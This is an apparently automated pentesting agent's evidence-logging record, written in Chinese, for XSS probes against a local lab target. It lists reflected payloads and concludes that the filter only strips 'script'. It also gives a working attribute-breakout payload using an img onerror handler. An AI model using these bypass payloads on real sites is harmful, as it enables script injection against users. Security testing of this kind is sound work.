# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"GET /page?name=\u003cpayload\u003e x5 (do_http_request fuzztag)","evidence_content":"主体：http://127.0.0.1:33066/page?name=。动作：5 组单变量 GET（concurrent=1，均 200，无 transport error）。观测（反射上下文均为 \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"PAYLOAD\"\u003e）：\n1) name=hello → value=\"hello\"（基线，900B）\n2) name=\u003cXSS\u003e → value=\"\u003cXSS\u003e\"（尖括号完整保留，未 HTML 实体编码，900B）\n3) name=\"`'\u003e\u003cXSS\u003e → value=\"\"`'\u003e\u003cXSS\u003e\"（双引号、反引号、单引号、\u003e 均原样保留并成功闭合 value 属性，904B）\n4) name=\u003cscript\u003ealert('XSS')\u003c/script\u003e → value=\"\u003c\u003ealert('XSS')\u003c/\u003e\"（\u003cscript\u003e 与 \u003c/script\u003e 被替换为空标签 \u003c\u003e / \u003c/\u003e，关键字 script 被删除，912B）\n5) name=\u003cimg src=x onerror=alert('XSS')\u003e → value=\"\u003cimg src=x onerror=alert('XSS')\u003e\"（img 标签与 onerror 事件完整保留，927B）\n控制含义：过滤规则仅为删除 script 关键字（大小写未验证），无 HTML 实体编码、无引号转义、无其他标签/事件黑名单。payload 位于双引号属性值内，\"\u003e\" 原样回显，可用 \" 闭合属性后再注入任意标签/事件处理器，例如 name=\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e。","evidence_id":"xss_filter_analysis","identifier":"save_xss_filter_analysis","tool_call_id":"call_01_1tlmfwjta6ck31d2mw24bsak","tool_name":"do_http_request"}
```

